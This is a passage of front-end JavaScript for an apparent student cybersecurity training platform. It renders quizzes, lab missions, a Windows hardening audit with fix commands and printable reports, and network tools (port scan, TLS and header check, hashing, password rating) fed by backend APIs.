    if (!run || !run.result || run.silent) { banner.className = "banner neutral"; banner.textContent = t("xss_ready_msg"); return; }
    const r = run.result;
    banner.className = `banner ${r.kind}`;
    banner.textContent = r.executed ? t("xss_res_exec", { n: r.executed }) : r.blocked ? t("xss_res_csp", { n: r.blocked }) : r.hasMarkup && run.def.encode ? t("xss_res_encoded") : r.hasMarkup ? t("log_xss_inert") : t("xss_res_benign");
  }

  function rerenderLabPanels() {
    renderSqliResult();
    renderMitm();
    renderPortMatrix();
    renderXssBanner();
    renderXssSource();
  }

  /* ---------------- missions & quiz */
  function completeMission(id) {
    if (state.progress.missions[id]) return;
    state.progress.missions[id] = true;
    saveProgress();
    let name = id;
    for (const lab of LABS) { const m = window.MISSIONS[lab].find((x) => x.id === id); if (m) name = L(m); }
    addLog("win", t("mission_unlocked", { name }));
    toast(`🏆 ${t("mission_unlocked", { name })}`, "win");
    renderMissions(id);
    renderOverview();
  }

  function renderMissions(justId) {
    const ms = window.MISSIONS[state.lab];
    $("#missionList").innerHTML = ms.map((m) => {
      const done = !!state.progress.missions[m.id];
      return `<li class="${done ? "done" : ""}${justId === m.id ? " just" : ""}"><span class="m-check"><svg><use href="#i-check"/></svg></span><span>${esc(L(m))}</span></li>`;
    }).join("");
    updateQuizChip();
  }

  function quizState(lab) {
    const q = state.progress.quiz[lab] || (state.progress.quiz[lab] = { idx: 0, answers: [] });
    q.answers = q.answers || [];
    q.idx = q.idx || 0;
    return q;
  }
  function updateQuizChip() {
    const q = quizState(state.lab);
    const score = q.answers.filter((a) => a === true).length;
    const chip = $("#quizScoreChip");
    chip.textContent = t("quiz_score", { score, total: window.QUIZ_BANK[state.lab].length });
    chip.className = `chip ${score === window.QUIZ_BANK[state.lab].length ? "c-green" : "c-violet"}`;
  }

  function renderQuiz() {
    const lab = state.lab;
    const bank = window.QUIZ_BANK[lab];
    const qs = quizState(lab);
    const box = $("#quizBox");
    const dots = bank.map((_, i) => `<i class="${qs.answers[i] === true ? "ok" : qs.answers[i] === false ? "bad" : i === qs.idx ? "cur" : ""}"></i>`).join("");
    if (qs.idx >= bank.length) {
      const score = qs.answers.filter((a) => a === true).length;
      box.innerHTML = `<div class="quiz-done"><b>${score}/${bank.length}</b><p>${esc(t("quiz_done", { score, total: bank.length }))}</p>
        <div class="quiz-foot" style="justify-content:center"><div class="quiz-dots">${dots}</div><button class="btn btn-ghost btn-sm" data-action="quiz-retry">${esc(t("quiz_retry"))}</button></div></div>`;
      updateQuizChip();
      return;
    }
    const item = bank[qs.idx];
    const answered = qs.answers[qs.idx];
    const chosen = qs.chosen;
    const letters = state.lang === "ar" ? ["أ", "ب", "ج", "د"] : ["A", "B", "C", "D"];
    const opts = item.options.map((o, i) => {
      let cls = "";
      if (answered !== undefined && answered !== null) {
        if (i === item.answer) cls = "correct";
        else if (i === chosen) cls = "wrong";
      }
      return `<button class="quiz-opt ${cls}" data-quiz-opt="${i}" ${answered !== undefined && answered !== null ? "disabled" : ""}><span class="letter">${letters[i]}</span><span>${esc(L(o))}</span></button>`;
    }).join("");
    const fb = answered === undefined || answered === null ? "" :
      `<div class="quiz-feedback ${answered ? "ok" : "bad"}"><b>${esc(answered ? t("quiz_correct") : t("quiz_wrong"))}</b> ${esc(L(item.explain))}</div>`;
    box.innerHTML = `<span class="quiz-meta">${qs.idx + 1} / ${bank.length}</span><p class="quiz-q">${esc(L(item.q))}</p><div class="quiz-opts">${opts}</div>${fb}
      <div class="quiz-foot"><div class="quiz-dots">${dots}</div>${fb ? `<button class="btn btn-primary btn-sm" data-action="quiz-next">${esc(t("quiz_next"))}</button>` : ""}</div>`;
    updateQuizChip();
  }

  function answerQuiz(i) {
    const lab = state.lab;
    const qs = quizState(lab);
    const item = window.QUIZ_BANK[lab][qs.idx];
    if (!item || (qs.answers[qs.idx] !== undefined && qs.answers[qs.idx] !== null)) return;
    qs.answers[qs.idx] = i === item.answer;
    qs.chosen = i;
    saveProgress();
    renderQuiz();
    renderOverview();
  }

  /* ================================================================ auditor */
  const FINDING_ICON = { fw_profiles: "i-shield", av_defender: "i-shield", password_policy: "i-lock", ps_exec_policy: "i-term", win_update: "i-refresh" };

  function renderAuditEmpty() {
    $("#auditScoreVal").textContent = "--";
    $("#auditGradeBadge").textContent = "";
    $("#auditHostOs").textContent = t("audit_none");
    $("#auditHostMeta").textContent = "";
    $("#auditTimestamp").textContent = "";
    $("#scoreGaugeArc").style.strokeDashoffset = 515.2;
    $("#sevBar").innerHTML = "";
    $("#sevLegend").innerHTML = "";
    $("#kpiGrid").innerHTML = ["kpi_firewall", "kpi_defender", "kpi_ports", "kpi_pwd", "kpi_exec", "kpi_update"].map((k) =>
      `<div class="kpi"><div class="kpi-head"><span>${esc(t(k))}</span></div><div class="kpi-val">—</div><div class="kpi-sub">${esc(t("st_unknown"))}</div></div>`).join("");
    $("#auditFindingsBody").innerHTML = `<tr><td colspan="5" class="empty">${esc(t("audit_none"))}</td></tr>`;
    $("#sevFilter").innerHTML = "";
    $("#findingsCountChip").textContent = "";
    $("#auditDemoBanner").classList.add("hidden");
  }

  async function runAudit() {
    const btn = $("#btnRunAudit");
    if (btn.disabled) return;
    switchView("auditor");
    btn.disabled = true;
    $("#btnRunAuditText").textContent = t("btn_scanning");
    $("#auditProgress").classList.remove("hidden");
    $("#auditProgressText").textContent = t("audit_progress");
    const [data] = await Promise.all([api("/api/audit/run", {}), sleep(600)]);
    btn.disabled = false;
    $("#btnRunAuditText").textContent = t("btn_run_audit");
    $("#auditProgress").classList.add("hidden");
    if (!data || !data.findings) { toast(t("toast_audit_fail", { msg: errText(data) }), "bad"); return; }
    state.history = [data, ...state.history.filter((h) => h.audit_id !== data.audit_id)].slice(0, 20);
    renderAudit(data, true);
    renderHistory();
    renderOverview();
    toast(t("toast_audit_done", { score: data.score, grade: data.grade }), data.score >= 70 ? "ok" : "bad");
  }

  function kpiCard(key, cls, val, sub, icon) {
    return `<div class="kpi ${cls}"><div class="kpi-head"><span>${esc(t(key))}</span><svg><use href="#${icon}"/></svg></div>
      <div class="kpi-val">${esc(val)}</div><div class="kpi-sub">${esc(sub)}</div></div>`;
  }
  const sevCls = (sev) => (sev === "Pass" ? "ok" : sev === "Critical" || sev === "High" ? "bad" : sev ? "warn" : "");

  function renderAudit(a, animate) {
    state.audit = a;
    $("#auditDemoBanner").classList.toggle("hidden", !a.demo);
    // gauge
    const arc = $("#scoreGaugeArc");
    arc.style.strokeDashoffset = 515.2 * (1 - Math.max(0, Math.min(100, a.score)) / 100);
    arc.style.stroke = a.score >= 80 ? "" : a.score >= 60 ? "var(--amber)" : "var(--red)";
    const val = $("#auditScoreVal");
    if (animate) {
      const start = performance.now();
      const tick = (now) => { const k = Math.min(1, (now - start) / 1000); val.textContent = Math.round(a.score * (1 - Math.pow(1 - k, 3))); if (k < 1) requestAnimationFrame(tick); };
      requestAnimationFrame(tick);
    } else val.textContent = a.score;
    const gb = $("#auditGradeBadge");
    gb.textContent = t("grade", { g: a.grade });
    gb.className = `grade g-${a.grade}`;
    const h = a.host || {};
    $("#auditHostOs").textContent = `${h.hostname || ""} · ${h.os_name || ""}`;
    $("#auditHostMeta").textContent = t("host_meta", { ip: h.ip_address || "-", arch: h.architecture || "-", user: h.username || "-" });
    $("#auditTimestamp").textContent = `${a.audit_id} · ${a.timestamp}`;
    // severity bar + legend
    const c = a.severity_counts || {};
    const total = SEVS.reduce((s, k) => s + (c[k] || 0), 0) || 1;
    $("#sevBar").innerHTML = SEVS.filter((k) => c[k]).map((k) => `<i class="s-${k}" style="flex-grow:${c[k] / total}" title="${esc(t("sev_" + k))}: ${c[k]}"></i>`).join("");
    $("#sevLegend").innerHTML = SEVS.map((k) => `<span><i class="s-${k}" style="background:var(--${{ Critical: "red", High: "orange", Medium: "amber", Low: "cyan", Pass: "green" }[k]})"></i>${esc(t("sev_" + k))} <b>${c[k] || 0}</b></span>`).join("");
    // KPIs
    const s = a.summary || {};
    const byId = Object.fromEntries((a.findings || []).map((f) => [f.id, f]));
    const fw = s.firewall || {}, av = s.defender || {}, ports = s.ports || {}, pwd = s.password_policy || {}, ep = s.execution_policy || {}, wu = s.windows_update || {};
    const fwSt = { active: "st_ok", partial: "st_partial", disabled: "st_bad" }[fw.status] || "st_unknown";
    const avSt = { protected: "st_ok", at_risk: "st_bad" }[av.status] || "st_unknown";
    const fPorts = ports.flagged_count || 0;
    const portSev = fPorts ? ((ports.flagged_ports || []).some((p) => p.severity === "Critical") ? "Critical" : "High") : "Pass";
    $("#kpiGrid").innerHTML = [
      kpiCard("kpi_firewall", sevCls(byId.fw_profiles?.severity), t(fwSt), fw.disabled && fw.disabled.length ? t("kpi_fw_off", { list: fw.disabled.join(", ") }) : t("kpi_fw_sub", { active: fw.active_count ?? 0, total: fw.total ?? 3 }), "i-shield"),
      kpiCard("kpi_defender", sevCls(byId.av_defender?.severity), t(avSt), av.sig_age != null ? `${av.product || ""} · ${t("kpi_av_sig", { n: av.sig_age })}` : t("kpi_av_sub", { product: av.product || "-" }), "i-shield"),
      kpiCard("kpi_ports", sevCls(portSev), String(fPorts), `${t("kpi_ports_sub", { total: ports.total_listening ?? 0 })}${fPorts ? " · " + (ports.flagged_ports || []).map((p) => p.port).join(", ") : ""}`, "i-radar"),
      kpiCard("kpi_pwd", sevCls(byId.password_policy?.severity), pwd.passed ? t("pwd_compliant") : t("pwd_weak"), t("kpi_pwd_sub", { len: pwd.min_length ?? "?", lock: pwd.lockout_threshold ?? "?" }), "i-lock"),
      kpiCard("kpi_exec", sevCls(byId.ps_exec_policy?.severity), ep.effective || t("st_unknown"), ep.source ? t("kpi_exec_sub", { src: ep.source }) : "", "i-term"),
      kpiCard("kpi_update", sevCls(byId.win_update?.severity), wu.days_ago != null ? `${wu.days_ago} ${state.lang === "ar" ? "يوم" : "d"}` : t("st_unknown"), wu.days_ago != null ? t("kpi_update_sub", { n: wu.days_ago }) : t("kpi_update_unknown"), "i-refresh"),
    ].join("");
    renderFindings();
  }

  function renderFindings() {
    const a = state.audit;
    if (!a) return;
    const all = a.findings || [];
    const c = a.severity_counts || {};
    $("#sevFilter").innerHTML = [`<button class="fpill ${state.sevFilter === "all" ? "active" : ""}" data-sev-filter="all">${esc(t("filter_all"))} <em>${all.length}</em></button>`]
      .concat(SEVS.map((k) => `<button class="fpill ${state.sevFilter === k ? "active" : ""} ${c[k] ? "" : "empty"}" data-sev-filter="${k}" data-sev="${k}"><span class="fdot"></span>${esc(t("sev_" + k))} <em>${c[k] || 0}</em></button>`)).join("");
    const q = state.search.trim().toLowerCase();
    const rows = all.filter((f) => (state.sevFilter === "all" || f.severity === state.sevFilter) &&
      (!q || [f.name_en, f.name_ar, f.category_en, f.category_ar, f.status_en, f.status_ar, f.cis].join(" ").toLowerCase().includes(q)));
    $("#findingsCountChip").textContent = t("findings_count", { shown: rows.length, total: all.length });
    $("#auditFindingsBody").innerHTML = rows.length ? rows.map((f) => `<tr>
      <td><span class="finding-name">${esc(pick(f, "name"))}</span><span class="finding-cis" dir="ltr">${esc(f.cis)}</span></td>
      <td>${esc(pick(f, "category"))}</td>
      <td><span class="sev sev-${esc(f.severity)}">${esc(t("sev_" + f.severity))}</span></td>
      <td>${esc(pick(f, "status"))}${f.unverified ? ` <span class="chip c-amber">${esc(t("unverified"))}</span>` : ""}</td>
      <td>${f.passed ? `<span class="c-green">✓ ${esc(t("passed"))}</span>` : `<button class="btn btn-ghost btn-sm" data-finding="${esc(f.id)}">${esc(t("btn_view_fix"))}</button>`}</td>
    </tr>`).join("") : `<tr><td colspan="5" class="empty">${esc(t("no_findings_match"))}</td></tr>`;
  }

  function openFix(id) {
    const f = (state.audit?.findings || []).find((x) => x.id === id);
    if (!f) return;
    $("#modalCisTag").textContent = f.cis;
    const sev = $("#modalSevTag");
    sev.className = `sev sev-${f.severity}`;
    sev.textContent = t("sev_" + f.severity);
    $("#modalTitle").textContent = pick(f, "name");
    $("#modalStatus").textContent = pick(f, "status");
    $("#modalDesc").textContent = pick(f, "description");
    $("#modalFixCmd").textContent = f.fix_command || t("no_fix_needed");
    $("#copyFixText").textContent = t("btn_copy_cmd");
    openModal("#fixModal");
  }

  let lastFocus = null;
  function openModal(sel) {
    lastFocus = document.activeElement;
    const m = $(sel);
    m.classList.remove("hidden");
    const first = m.querySelector("button");
    if (first) first.focus();
  }
  function closeModals() {
    $$(".modal").forEach((m) => m.classList.add("hidden"));
    if (lastFocus && lastFocus.focus) lastFocus.focus();
  }

  async function copyText(text) {
    try {
      await navigator.clipboard.writeText(text);
      return true;
    } catch {
      const ta = document.createElement("textarea");
      ta.value = text;
      ta.setAttribute("readonly", "");
      ta.style.position = "fixed"; ta.style.opacity = "0";
      document.body.appendChild(ta);
      ta.select();
      let ok = false;
      try { ok = document.execCommand("copy"); } catch { ok = false; }
      ta.remove();
      return ok;
    }
  }

  function downloadPs1() {
    const a = state.audit || state.history[0];
    if (!a) { toast(t("toast_need_audit"), "bad"); return; }
    const link = document.createElement("a");
    link.href = `/api/audit/hardening-script?id=${encodeURIComponent(a.audit_id)}`;
    link.download = `CyberShield_Hardening_${a.audit_id}.ps1`;
    document.body.appendChild(link);
    link.click();
    link.remove();
    toast(t("toast_ps1", { id: a.audit_id }), "ok");
  }

  function printReport(audit) {
    const a = audit || state.audit || state.history[0];
    if (!a) { toast(t("toast_need_audit"), "bad"); return; }
    const c = state.cfg;
    const g = (k) => (state.lang === "ar" ? c[k + "_ar"] : c[k + "_en"]) || c[k + "_en"] || "";
    const h = a.host || {};
    const counts = a.severity_counts || {};
    const rows = (a.findings || []).map((f) => `<tr>
      <td><b>${esc(pick(f, "name"))}</b><div class="desc" dir="ltr">${esc(f.cis)}</div></td>
      <td><span class="pr-sevtag ${esc(f.severity)}">${esc(t("sev_" + f.severity))}</span></td>
      <td>${esc(pick(f, "status"))}<div class="desc">${esc(pick(f, "description"))}</div></td>
      <td>${f.passed ? "—" : `<code>${esc(f.fix_command || "")}</code>`}</td></tr>`).join("");
    $("#printableReport").innerHTML = `
      <div class="pr-band">
        <div class="pr-band-l"><div class="pr-mark"><svg viewBox="0 0 24 24" fill="none" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M12 2L4 5v6c0 5.55 3.84 10.74 8 12 4.16-1.26 8-6.45 8-12V5l-8-3z"/><path d="M9 12l2 2 4-4"/></svg></div>
          <div><h1>${esc(t("rep_title"))}</h1><p>${esc(t("rep_sub"))}</p></div></div>
        <div class="pr-brand"><b>${esc(g("college"))}</b>${esc(g("department"))}<br>${esc(g("platform_name"))}</div></div>
      ${a.demo ? `<div class="pr-demo">${esc(t("rep_demo"))}</div>` : ""}
      <div class="pr-grid">
        <div class="pr-box pr-score"><div class="pr-ring" style="--p:${Number(a.score) || 0};--ring-c:${a.score >= 80 ? "#0e9f6e" : a.score >= 60 ? "#c27803" : "#dc2c3c"}"><div><b>${a.score}</b></div></div><span>${esc(t("rep_score"))} <span dir="ltr">/100</span> · ${esc(t("rep_grade"))} ${esc(a.grade)}</span></div>
        <div class="pr-box"><table>
          <tr><td>${esc(t("rep_audit_id"))}</td><td dir="ltr">${esc(a.audit_id)}</td></tr>
          <tr><td>${esc(t("rep_date"))}</td><td dir="ltr">${esc(a.timestamp)}</td></tr>
          <tr><td>${esc(t("rep_checks"))}</td><td>${esc(t("rep_checks_val", { passed: a.passed_checks, failed: a.failed_checks, total: a.total_checks }))}</td></tr>
        </table></div>
        <div class="pr-box"><table>
          <tr><td>${esc(t("rep_host"))}</td><td dir="ltr">${esc(h.hostname)}</td></tr>
          <tr><td>${esc(t("rep_os"))}</td><td>${esc(h.os_name)} ${esc(h.os_version || "")}</td></tr>
          <tr><td>${esc(t("rep_ip"))}</td><td dir="ltr">${esc(h.ip_address)}</td></tr>
          <tr><td>${esc(t("rep_user"))}</td><td dir="ltr">${esc(h.username)}</td></tr>
        </table></div>
      </div>
      <h2 class="pr-h2">${esc(t("rep_sev_summary"))}</h2>
      <div class="pr-sev">${SEVS.map((k) => `<div class="${k}"><b>${counts[k] || 0}</b>${esc(t("sev_" + k))}</div>`).join("")}</div>
      <h2 class="pr-h2">${esc(t("rep_findings"))}</h2>
      <table class="pr-table"><thead><tr><th style="width:24%">${esc(t("col_check"))}</th><th style="width:10%">${esc(t("col_severity"))}</th><th style="width:33%">${esc(t("col_status"))} / ${esc(t("rep_desc"))}</th><th>${esc(t("rep_fix"))}</th></tr></thead><tbody>${rows}</tbody></table>
      <div class="pr-sign">
        <div><b>${esc(t("rep_sign_student"))}</b>${esc(g("student"))} — ${esc(g("stage"))}</div>
        <div><b>${esc(t("rep_sign_supervisor"))}</b>&nbsp;</div>
        <div><b>${esc(t("rep_sign_date"))}</b>&nbsp;</div>
      </div>
      <div class="pr-foot">${esc(t("rep_footer", { engine: a.engine || "", college: g("college"), dept: g("department") }))}</div>`;
    const prevTitle = document.title;
    document.title = `CyberShield_Report_${a.audit_id}`;
    setTimeout(() => { window.print(); document.title = prevTitle; }, 60);
  }

  /* ================================================================ reports */
  async function loadHistory() {
    const data = await api("/api/audit/history");
    if (Array.isArray(data)) {
      state.history = data;
      if (!state.audit && data[0]) renderAudit(data[0], false);
    }
    renderHistory();
    renderOverview();
  }

  function renderHistory() {
    const list = state.history;
    $("#navReportsCount").textContent = list.length;
    $("#trendChip").textContent = t("trend_chip", { n: list.length });
    $("#reportsHistoryBody").innerHTML = list.length ? list.map((a) => `<tr>
      <td class="mono">${esc(a.audit_id)} ${a.demo ? `<span class="chip c-amber">${esc(t("demo_tag"))}</span>` : ""}</td>
      <td class="mono">${esc(a.timestamp)}</td>
      <td>${esc(a.host?.hostname || "-")}</td>
      <td><b class="${a.score >= 80 ? "c-green" : a.score >= 60 ? "c-amber" : "c-red"}">${a.score}</b> <span class="muted small">/100 · ${esc(a.grade)}</span></td>
      <td><div class="btn-row"><button class="btn btn-ghost btn-sm" data-history-open="${esc(a.audit_id)}">${esc(t("btn_view"))}</button><button class="btn btn-ghost btn-sm" data-history-print="${esc(a.audit_id)}">${esc(t("btn_print"))}</button></div></td>
    </tr>`).join("") : `<tr><td colspan="5" class="empty">${esc(t("history_empty"))}</td></tr>`;
    renderTrend();
  }

  function renderTrend() {
    const box = $("#scoreTrend");
    const pts = state.history.slice().reverse();
    if (!pts.length) { box.innerHTML = `<div class="empty">${esc(t("trend_empty"))}</div>`; return; }
    const w = 1000, hgt = 170, padL = 34, padR = 14, padT = 12, padB = 24;
    const gw = w - padL - padR, gh = hgt - padT - padB;
    const x = (i) => padL + (pts.length === 1 ? gw / 2 : (gw * i) / (pts.length - 1));
    const y = (v) => padT + gh - (v / 100) * gh;
    const line = pts.map((p, i) => `${i ? "L" : "M"}${x(i).toFixed(1)},${y(p.score).toFixed(1)}`).join(" ");
    const area = `${line} L${x(pts.length - 1).toFixed(1)},${padT + gh} L${x(0).toFixed(1)},${padT + gh} Z`;
    const grid = [0, 25, 50, 75, 100].map((v) => `<line class="t-grid" x1="${padL}" x2="${w - padR}" y1="${y(v)}" y2="${y(v)}"/><text x="${padL - 8}" y="${y(v) + 3.5}" text-anchor="end">${v}</text>`).join("");
    const dots = pts.map((p, i) => `<circle class="t-dot" cx="${x(i)}" cy="${y(p.score)}" r="4"><title>${esc(p.audit_id)}: ${p.score}</title></circle>`).join("");
    const labels = pts.map((p, i) => (pts.length <= 8 || i % Math.ceil(pts.length / 8) === 0 ? `<text x="${x(i)}" y="${hgt - 6}" text-anchor="middle">${esc(p.timestamp.slice(5, 16))}</text>` : "")).join("");
    box.innerHTML = `<svg viewBox="0 0 ${w} ${hgt}" preserveAspectRatio="none" dir="ltr" role="img" aria-label="${esc(t("trend_title"))}">
      <defs><linearGradient id="trendGrad" x1="0" y1="0" x2="0" y2="1"><stop offset="0" class="ts-a"/><stop offset="1" class="ts-b"/></linearGradient></defs>
      ${grid}<path class="t-area" d="${area}"/><path class="t-line" d="${line}" vector-effect="non-scaling-stroke"/>${dots}${labels}</svg>`;
  }

  function confirmClear() {
    $("#confirmTitle").textContent = t("confirm_clear_title");
    $("#confirmText").textContent = t("confirm_clear_text");
    $("#confirmOk").textContent = t("confirm_clear_ok");
    openModal("#confirmModal");
  }
  async function clearHistory() {
    closeModals();
    const data = await api("/api/audit/clear", {});
    if (data && data.ok === false) { toast(errText(data), "bad"); return; }
    state.history = [];
    state.audit = null;
    renderAuditEmpty();
    renderHistory();
    renderOverview();
    toast(t("toast_history_cleared"), "ok");
  }

  /* ================================================================ toolkit */
  function selectTool(tool) {
    state.tool = tool;
    $$("#toolTabs .tab").forEach((b) => b.classList.toggle("active", b.dataset.tool === tool));
    $$(".tool-panel").forEach((p) => p.classList.toggle("hidden", p.dataset.toolPanel !== tool));
    if (tool === "net" && !state.netLoaded) loadNetSnapshot();
  }

  async function loadNetSnapshot() {
    const btn = $("#btnRefreshNet");
    if (btn.disabled) return;
    btn.disabled = true;
    state.netLoaded = true;
    $("#liveConnBody").innerHTML = `<tr><td colspan="4" class="empty">${esc(t("loading"))}</td></tr>`;
    const data = await api("/api/net/snapshot", {});
    btn.disabled = false;
    state.cache.net = data;
    renderNet();
  }

  function renderNet() {
    const d = state.cache.net;
    if (!d) return;
    $("#netUnsupported").classList.toggle("hidden", d.platform_supported !== false);
    const ifs = d.interfaces || [];
    $("#netInterfacesRow").innerHTML = ifs.map((i, idx) => `<div class="iface ${idx === 0 && i.Gateway !== "N/A" ? "uplink" : ""}"><b>${esc(i.InterfaceAlias)}</b>
      <div class="mono">${esc(i.IPv4)}</div><div class="muted small">${esc(t("iface_gw"))}: <span class="mono">${esc(i.Gateway)}</span></div>
      ${i.DNS ? `<div class="muted small">${esc(t("iface_dns"))}: <span class="mono">${esc(i.DNS)}</span></div>` : ""}</div>`).join("");
    const alerts = d.arp_alerts || [];
    const ab = $("#arpAlertBox");
    ab.classList.toggle("hidden", !alerts.length);
    ab.className = `banner danger${alerts.length ? "" : " hidden"}`;
    ab.innerHTML = alerts.map((a) => esc(pick(a, "message"))).join("<br>");
    const badge = $("#arpGuardBadge");
    if (d.platform_supported === false) { badge.textContent = t("arp_ready"); badge.className = "chip c-cyan"; }
    else if (alerts.length) { badge.textContent = t("arp_alert_n", { n: alerts.length }); badge.className = "chip c-red"; }
    else { badge.textContent = t("arp_clean"); badge.className = "chip c-green"; }
    const conns = d.connections || [];
    $("#connCountChip").textContent = t("conn_chip", { est: d.established_count || 0, listen: d.listening_count || 0, flag: d.flagged_count || 0 });
    $("#connCountChip").className = `chip ${d.flagged_count ? "c-red" : ""}`;
    $("#liveConnBody").innerHTML = conns.length ? conns.map((c) => `<tr class="${c.flagged ? "row-flag" : ""}">
      <td>${esc(c.process)} <span class="muted small mono">${c.pid ? "#" + c.pid : ""}</span>${c.flagged ? ` <span class="sev sev-Critical">${esc(t("flagged"))}</span>` : ""}</td>
      <td class="mono">${esc(c.local)}</td><td class="mono">${esc(c.remote)}</td><td>${esc(t("tcp_" + c.state) !== "tcp_" + c.state ? t("tcp_" + c.state) : c.state)}</td></tr>`).join("")
      : `<tr><td colspan="4" class="empty">${esc(t("no_data"))}</td></tr>`;
    const arp = d.arp_entries || [];
    $("#arpCountChip").textContent = t("arp_chip", { n: arp.length });
    const spoofed = new Set(alerts.map((a) => a.mac));
    $("#liveArpBody").innerHTML = arp.length ? arp.map((e) => `<tr class="${spoofed.has(e.mac) ? "row-flag" : ""}">
      <td class="mono">${esc(e.ip)}</td><td class="mono">${esc(e.mac)}</td>
      <td>${esc(t("type_" + e.type) !== "type_" + e.type ? t("type_" + e.type) : e.type)}${e.broadcast ? ` <span class="muted small">· ${esc(t("broadcast"))}</span>` : ""}</td></tr>`).join("")
      : `<tr><td colspan="3" class="empty">${esc(t("no_data"))}</td></tr>`;
  }

  async function runScan() {
    const ip = $("#scanTargetIp").value.trim();
    const btn = $("#btnStartRealScan");
    if (btn.disabled || !ip) return;
    btn.disabled = true;
    const sb = $("#scanSummaryBanner");
    sb.className = "banner info";
    sb.textContent = t("scan_running", { target: ip });
    const data = await api("/api/net/portscan", { ip });
    btn.disabled = false;
    state.cache.scan = data;
    renderScan();
  }

  function renderScan() {
    const d = state.cache.scan;
    if (!d) return;
    const sb = $("#scanSummaryBanner");
    if (!d.ok) {
      sb.className = "banner danger";
      sb.textContent = errText(d);
      $("#realScanBody").innerHTML = "";
      return;
    }
    sb.className = `banner ${d.high_risk_count ? "danger" : d.open_count ? "warn" : "ok"}`;
    sb.textContent = t("scan_summary", { target: d.target, open: d.open_count, scanned: d.scanned_count, ms: d.duration_ms, risk: d.high_risk_count });
    $("#realScanBody").innerHTML = d.results.map((r) => `<tr class="${r.state === "OPEN" && (r.risk === "Critical" || r.risk === "High") ? "row-flag" : ""}">
      <td class="mono"><b>${r.port}</b></td><td>${esc(r.service)}</td>
      <td><span class="sev ${r.state === "OPEN" ? "sev-Medium" : r.state === "FILTERED" ? "sev-Low" : "sev-Pass"}">${esc(t("state_" + r.state))}</span></td>
      <td class="mono">${r.latency_ms} ms</td><td class="mono small">${esc(r.banner || "—")}</td>
      <td>${r.state === "OPEN" ? `<span class="sev sev-${esc(r.risk)}">${esc(t("sev_" + r.risk))}</span>` : "—"}</td></tr>`).join("");
  }

  async function runTls() {
    const domain = $("#tlsDomainInput").value.trim();
    const btn = $("#btnInspectTls");
    if (btn.disabled || !domain) return;
    btn.disabled = true;
    const eb = $("#tlsErrorBanner");
    eb.className = "banner info";
    eb.textContent = t("tls_inspecting", { d: domain });
    const data = await api("/api/net/tls", { domain });
    btn.disabled = false;
    state.cache.tls = data;
    renderTls();
  }

  function renderTls() {
    const d = state.cache.tls;
    if (!d) return;
    const eb = $("#tlsErrorBanner");
    if (!d.ok) {
      eb.className = "banner danger";
      eb.textContent = errText(d);
      $("#tlsResultArea").classList.add("hidden");
      return;
    }
    const tls = d.tls || {};
    if (tls.verified === false) { eb.className = "banner danger"; eb.textContent = t("tls_not_verified", { err: tls.verify_error || "" }); }
    else eb.className = "banner hidden";
    $("#tlsResultArea").classList.remove("hidden");
    $("#tlsProtoChip").textContent = tls.protocol || "-";
    $("#tlsProtoChip").className = `chip ${tls.verified === false ? "c-red" : /1\.[23]/.test(tls.protocol || "") ? "c-green" : "c-amber"}`;
    const days = tls.days_remaining;
    const kv = [
      [t("tls_protocol"), tls.protocol, true],
      [t("tls_cipher"), tls.cipher_suite, true],
      [t("tls_bits"), tls.cipher_bits, true],
      [t("tls_cn"), tls.common_name, true],
      [t("tls_issuer"), tls.issuer_org],
      [t("tls_expires"), `${tls.expires_on || "-"} · ${days == null ? "" : days < 0 ? t("tls_expired", { n: -days }) : t("tls_days", { n: days })}`],
      [t("tls_san"), tls.san_count, true],
      [t("tls_http"), d.http_status, true],
      [t("tls_server"), `${d.server_header || "—"}${d.server_leaks_version ? ` (${t("tls_leaks")})` : ""}`],
      [t("tls_verified").replace(/:.*/, ""), tls.verified === false ? "✗" : "✓"],
    ];
    $("#tlsMetaGrid").innerHTML = kv.map(([k, v, m]) => `<span class="k">${esc(k)}</span><span class="v${m ? " mono" : ""}">${esc(v ?? "-")}</span>`).join("");
    const g = d.header_grade;
    $("#tlsGradeChip").textContent = t("tls_grade_chip", { g, s: d.header_score });
    $("#tlsGradeChip").className = `chip ${g === "A" || g === "B" ? "c-green" : g === "C" ? "c-amber" : "c-red"}`;
    $("#tlsHeadersBody").innerHTML = (d.headers || []).map((h) => `<tr>
      <td><b class="mono">${esc(h.header)}</b><div class="muted small">${esc(pick(h, "description"))}</div></td>
      <td><span class="sev ${h.present ? (h.weak ? "sev-Medium" : "sev-Pass") : "sev-Critical"}">${esc(h.present ? (h.weak ? t("hdr_weak") : t("hdr_present")) : t("hdr_missing"))}</span></td>
      <td class="mono small">${esc((h.value || "—").slice(0, 120))}</td></tr>`).join("");
  }

  async function runHash() {
    const data = await api("/api/net/crypto", { mode: "hash", text: $("#hashInputText").value, expected_hash: $("#hashExpectedInput").value });
    state.cache.hash = data;
    renderHash();
  }
  function renderHash() {
    const d = state.cache.hash;
    if (!d) return;
    if (!d.ok) { toast(errText(d), "bad"); return; }
    const weak = { md5: true, sha1: true };
    const matchKey = d.integrity_match ? d.integrity_match.toLowerCase().replace("-", "_") : null;
    $("#hashOutputBox").innerHTML = `<span class="muted small">${esc(t("hash_bytes", { n: d.bytes }))}</span>` + Object.entries(d.hashes).map(([alg, h]) => `<div class="hash-row ${alg === matchKey ? "match" : ""}">
      <b>${esc(alg.toUpperCase().replace("_", "-"))}</b><code>${esc(h)}</code>${weak[alg] ? `<span class="weak">${esc(t("hash_weak"))}</span>` : `<button class="icon-btn" data-copy="${esc(h)}" aria-label="copy"><svg><use href="#i-copy"/></svg></button>`}</div>`).join("");
    const ib = $("#hashIntegrityBanner");
    if (!d.integrity_checked) { ib.className = "banner hidden"; return; }
    ib.className = `banner ${d.integrity_match ? "ok" : "danger"}`;
    ib.textContent = d.integrity_match ? t("hash_match", { alg: d.integrity_match }) : t("hash_nomatch");
  }

  let pwdTimer = null;
  function schedulePwd() {
    clearTimeout(pwdTimer);
    pwdTimer = setTimeout(runPwd, 220);
  }
  async function runPwd() {
    const seq = ++state.pwdSeq;
    const data = await api("/api/net/crypto", { mode: "password", password: $("#pwdTestInput").value });
    if (seq !== state.pwdSeq) return; // a newer keystroke already won
    state.cache.pwd = data;
    renderPwd();
  }
  function renderPwd() {
    const d = state.cache.pwd;
    if (!d || !d.ok) return;
    const code = d.rating_code || "weak";
    const color = { weak: "var(--red)", moderate: "var(--amber)", strong: "var(--cyan)", very_strong: "var(--green)" }[code] || "var(--red)";
    const chip = $("#pwdRatingChip");
    chip.textContent = t("rating_" + code);
